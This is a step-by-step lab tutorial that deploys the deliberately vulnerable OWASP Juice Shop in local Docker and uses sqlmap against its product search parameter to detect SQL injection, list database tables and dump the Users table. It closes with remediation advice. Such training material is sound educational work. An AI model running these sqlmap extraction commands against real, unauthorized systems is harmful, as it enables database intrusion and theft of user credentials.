# OWASP Juice Shop SQL Injection Testing with SQLMap

This guide provides a comprehensive step-by-step walkthrough for deploying **OWASP Juice Shop** in a local Docker container and performing automated SQL Injection (SQLi) vulnerability assessments using **SQLMap**.

---

## 🛠️ Step 1: Environment Setup & Juice Shop Deployment

First, update system repositories, install Docker and Docker Compose, ensure the Docker daemon is enabled, and launch the OWASP Juice Shop container.

### 1. Update Package Index & Install Docker
```bash
sudo apt update
sudo apt install docker.io docker-compose -y
```

### 2. Enable and Start Docker Service
```bash
sudo systemctl enable --now docker
```

### 3. Pull OWASP Juice Shop Container Image
```bash
sudo docker pull bkimminich/juice-shop:latest
```

### 4. Run Juice Shop Application
Run the container interactively, exposing port `3000`:
```bash
sudo docker run --rm -p 3000:3000 bkimminich/juice-shop
```
> **Note:** Leaving off `-d` allows you to monitor backend logs in real-time. Once started, Juice Shop is accessible at `http://localhost:3000`.

---

## 🌐 Step 2: Identify Target Endpoint & Vector

1. Open your web browser and navigate to:
   ```text
   http://localhost:3000
   ```
2. Navigate to the product search feature or directly test the search API endpoint:
   ```text
   http://localhost:3000/rest/products/search?q=shirt
   ```
3. The search parameter `q` queries the database dynamically, making it a primary candidate for parameter-based SQL injection testing.

---

## 🔍 Step 3: SQLMap Verification & Installation

Open a **new terminal window** while keeping the Docker container running in the background.

### Check if SQLMap is Installed
```bash
sqlmap --version
```

### Install SQLMap (If Not Installed)
```bash
sudo apt update && sudo apt install sqlmap -y
```

---

## 🎯 Step 4: Vulnerability Scanning with SQLMap

Initiate an automated SQL injection assessment against parameter `q` using moderate scanning levels.

```bash
sqlmap -u "http://localhost:3000/rest/products/search?q=shirt" -p q --batch --level=2 --risk=1
```

### Flag Explanation:
- `-u`: Specifies the target URL.
- `-p q`: Explicitly tests parameter `q` (bypassing testing on other params).
- `--batch`: Runs in non-interactive mode using default automated responses.
- `--level=2`: Increases HTTP header tests (e.g., Cookie, User-Agent).
- `--risk=1`: Standard risk level for non-destructive payloads.

---

## 🗄️ Step 5: Database & Table Enumeration

OWASP Juice Shop uses **SQLite** as its default embedded database. When enumerating databases on SQLite endpoints, SQLMap may throw warnings regarding full schema fetching or multiple DBMS dialect interpretations.

### 1. Attempting Database Enumeration (`--dbs`)
```bash
sqlmap -u "http://localhost:3000/rest/products/search?q=shirt" -p q --cookie="<YOUR_COOKIE_IF_REQUIRED>" --dbs --batch
```
> *Note:* In SQLite architectures, traditional database separation doesn't exist in the same manner as MySQL/PostgreSQL. SQLMap may report warnings indicating that full DBMS listing isn't applicable or fetch limited database metadata.

### 2. Enumerating Tables (`--tables`)
To list all available tables within the underlying SQLite database directly, execute:
```bash
sqlmap -u "http://localhost:3000/rest/products/search?q=shirt" -p q --cookie="<YOUR_COOKIE_IF_REQUIRED>" --tables --batch
```
This command queries metadata tables (e.g., `sqlite_master`) to extract table names such as `Users`, `Products`, `Cards`, and `BasketItems`.

---

## 🔓 Step 6: Extracting Data (Dumping Users Table)

Once table names are confirmed, extract records from sensitive tables such as `Users`.

```bash
sqlmap -u "http://localhost:3000/rest/products/search?q=shirt" -p q --cookie="<YOUR_COOKIE_IF_REQUIRED>" -T Users --dump --batch
```

### Flag Breakdown:
- `-T Users`: Targets specifically the `Users` table.
- `--dump`: Extracts and outputs all rows and column values from the target table.
- `--cookie="..."`: Includes session/authentication headers if required by specific endpoints.

### Output Artifacts:
SQLMap saves full dump logs locally in standard format:
```text
~/.local/share/sqlmap/output/localhost/
```

---

## 🛡️ Remediation & Security Best Practices

1. **Parameterization / Prepared Statements:** Avoid string concatenation inside SQL queries. Use Object-Relational Mapping (ORM) parameterized calls or prepared statements.
2. **Input Validation & Sanitization:** Implement strict whitelist validation on incoming search queries.
3. **Principle of Least Privilege:** Restrict database account permissions so web application roles cannot perform administrative database queries.

---
*Disclaimer: This document is for educational and authorized security assessment testing purposes only.*
